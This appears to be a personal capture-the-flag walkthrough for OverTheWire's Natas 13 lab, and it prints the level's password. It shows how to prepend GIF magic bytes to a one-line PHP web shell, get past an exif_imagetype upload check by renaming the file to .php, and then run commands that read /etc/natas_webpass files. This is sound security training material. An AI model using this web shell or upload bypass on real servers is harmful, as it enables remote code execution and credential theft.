**Level info**
**URL** : http://natas13.natas.labs.overthewire.org/
**username** : natas13
**password** : trbs5pCjCrkuSknBBKHhaBxq6Wm1j3LC

**Previous level** : [[Natas 12 → 13 Walkthrough]]

After logging in, the main page should look like this:

![[natas13 main.png]]

The page says `For security reasons, we now only accept image files !`. To confirm that we take a look at the source code :

```php
<?php

function genRandomString() {
    $length = 10;
    $characters = "0123456789abcdefghijklmnopqrstuvwxyz";
    $string = "";
    
    for ($p = 0; $p < $length; $p++) {
        $string .= $characters[mt_rand(0, strlen($characters)-1)];
    }
    
    return $string;
}

function makeRandomPath($dir, $ext) {
    do {
    $path = $dir."/".genRandomString().".".$ext;
    } while(file_exists($path));
    return $path;
}

function makeRandomPathFromFilename($dir, $fn) {
    $ext = pathinfo($fn, PATHINFO_EXTENSION);
    return makeRandomPath($dir, $ext);
}

if(array_key_exists("filename", $_POST)) {
    $target_path = makeRandomPathFromFilename("upload", $_POST["filename"]);
    
    $err=$_FILES['uploadedfile']['error'];
    if($err){
        if($err === 2){
            echo "The uploaded file exceeds MAX_FILE_SIZE";
        } else{
            echo "Something went wrong :/";
        }
    } else if(filesize($_FILES['uploadedfile']['tmp_name']) > 1000) {
        echo "File is too big";
    } else if (! exif_imagetype($_FILES['uploadedfile']['tmp_name'])) {
        echo "File is not an image";
    } else {
        if(move_uploaded_file($_FILES['uploadedfile']['tmp_name'], $target_path)) {
            echo "The file <a href=\"$target_path\">$target_path</a> has been uploaded";
        } else{
            echo "There was an error uploading the file, please try again!";
        }
    }
} else {
?>

<?php print genRandomString(); ?> 

<?php } ?>
```

We see that most of the code is the same as the previous level ([[Natas 12 → 13 Walkthrough]]) but there are some differences. 

> [!The Same Code As The Previous Level] 
>The code starts with the genRandomString() function that generates a random 10 character long string containing either lower case characters or numbers.
>
>Then the makeRandomPath() function takes a directory and a file extension and creates a random, non-existing file path and keeps generating a random filename using genRandomString() and the given extension until it finds one that doesn’t already exist in the directory, then it returns a file path like upload/nr38nfe97g.png. 
>
>After that the makeRandomPathFromFilename() function extracts the file extension from $fn using pathinfo() then it calls makeRandomPath() to get a safe, non-colliding random path with the same extension.
>
>The file uploading works by checking if "filename" exists in the POST array. Then the makeRandomPathFromFilename() function is used to make a random path that doesn't exist. Then it checks the file size and if its bigger than 1000 bytes its rejected. If the file is smaller than 1000 bytes it gets moved to the secret path and it echoes a clickable link else it displays and error.

Then `$_FILES['uploadedfile']['error']` checks for any error uploads. If the error is 2 the file exceeded the file size limit set in the form. If there is a different error it displays a generic error message.

Then there is the [exif_imagetype](https://www.php.net/manual/en/function.exif-imagetype.php?ref=learnhacking.io) function that checks the binary data to confirm is the file is a type of image. That means that the first bytes are read by `exif_imagetype` to determine if the file is an image of some sort. Those first bytes of the file are also known as  [magic headers](https://en.wikipedia.org/wiki/List_of_file_signatures?ref=learnhacking.io).

 To bypass the `exif_imagetype` check we can either change those bytes with a `hex editor` or we can directly change the contents of the file itself. To do that we need a hex editor. We can use an application or a web based hex editor either will work.

The image types that are  going to be accepted : ''

| [IMAGETYPE_GIF](https://www.php.net/manual/en/image.constants.php#constant.imagetype-gif)         | **.gif**         |
| ------------------------------------------------------------------------------------------------- | ---------------- |
| [IMAGETYPE_JPEG](https://www.php.net/manual/en/image.constants.php#constant.imagetype-jpeg)       | **.jpeg**        |
| [IMAGETYPE_PNG](https://www.php.net/manual/en/image.constants.php#constant.imagetype-png)         | **.png**         |
| [IMAGETYPE_SWF](https://www.php.net/manual/en/image.constants.php#constant.imagetype-swf)         | **.swf**         |
| [IMAGETYPE_PSD](https://www.php.net/manual/en/image.constants.php#constant.imagetype-psd)         | **.psd**         |
| [IMAGETYPE_BMP](https://www.php.net/manual/en/image.constants.php#constant.imagetype-bmp)         | **.bmp**         |
| [IMAGETYPE_TIFF_II](https://www.php.net/manual/en/image.constants.php#constant.imagetype-tiff-ii) | **.tif / .tiff** |
| [IMAGETYPE_TIFF_MM](https://www.php.net/manual/en/image.constants.php#constant.imagetype-tiff-mm) | **.tif / .tiff** |
| [IMAGETYPE_JPC](https://www.php.net/manual/en/image.constants.php#constant.imagetype-jpc)         | **.jpc**         |
| [IMAGETYPE_JP2](https://www.php.net/manual/en/image.constants.php#constant.imagetype-jp2)         | **.jp2**         |
| [IMAGETYPE_JPX](https://www.php.net/manual/en/image.constants.php#constant.imagetype-jpx)         | **.jpx**         |
| [IMAGETYPE_JB2](https://www.php.net/manual/en/image.constants.php#constant.imagetype-jb2)         | **.jb2**         |
| [IMAGETYPE_SWC](https://www.php.net/manual/en/image.constants.php#constant.imagetype-swc)         | **.swc**         |
| [IMAGETYPE_IFF](https://www.php.net/manual/en/image.constants.php#constant.imagetype-iff)         | **.iff**         |
| [IMAGETYPE_WBMP](https://www.php.net/manual/en/image.constants.php#constant.imagetype-wbmp)       | **.wbmp**        |
| [IMAGETYPE_XBM](https://www.php.net/manual/en/image.constants.php#constant.imagetype-xbm)         | **.xbm**         |
| [IMAGETYPE_ICO](https://www.php.net/manual/en/image.constants.php#constant.imagetype-ico)         | **.ico**         |
| [IMAGETYPE_WEBP](https://www.php.net/manual/en/image.constants.php#constant.imagetype-webp)       | **.webp**        |
| [IMAGETYPE_AVIF](https://www.php.net/manual/en/image.constants.php#constant.imagetype-avif)       | **.avif**        |

With the use of [magic headers](https://en.wikipedia.org/wiki/List_of_file_signatures?ref=learnhacking.io) we find the file type we want and the `hex` values we need.
I decided to use the first one which is `.gif` and editing the `hex` code with [Hexed.it](https://hexed.it/) because its easy to use and no installation is required. 

The `Hexed.it` main page looks like this :

![[natas 13 hexed.it.png]]

The headers i will need :

![[natas13 gif magic header.png]]


I will use the same `webshell` as the previous level.

```php
<?php echo shell_exec($_GET['e'].' 2>&1'); ?>
```

So we click the `open file`  icon and we select the file from the previous level. If you want to experiment with `hex edit` you can click on the first dot next to the zeroed hex values and start typing just like normal and you will be able to see real time changes on the hex values.

Before we insert the new header the file looks like this :

![[natas13 hexed.it initial file.png]]

After we modify the file :

![[natas13 hexed.it modified file.png]]

Now the file is ready, we save it locally by pessing `ctrl + s` and choosing the location to store it. 

After that we can go back to the natas page and press the `Breowse` button and select the file we just saved but don't press the `Upload File` button yet. First we need to go to the inspect page just like the previous level and open the cascades and locate the `body` with a nested `div` and inside there is a `form` cascade. 

We need to change the extension of our file to `.php` because the code makes all selected files to `.jpg` before they get uploaded :

![[natas13 initial request.png]]

When we change it it should look like this :

![[natas13 modified request.png]]

Then we press upload file the page refreshes and now the is a clickable link displayed :

![[natas13 clickable link.png]]

Now we click it and we get redirected to the following site :

![[natas13 link page.png]]

Now we can execute any command we like be we need to insert `?e=` after the URL. The first thing we try, and see if everything works is `ls` :

![[natas13 rce ls.png]]

We see a bunch of files but our flag is nowhere to be seen. The next thing we try is to [cat](https://man7.org/linux/man-pages/man1/cat.1.html) the password file with the  direct path, just like the the two previous levels. The path is `/etc/natas_webpass/natasX` where `X` is the number of the target level. Also to write a space we need to write `%20` which is the space encoded in URL encoding. 

So the final URL should look like this :

![[natas13 final url.png]]

 After hitting enter the site refreshes and we get the following page :

![[natas13 final.png]]
Everything after `GIF87a` is the password for the next level.

And there you have it. Enjoy the next level.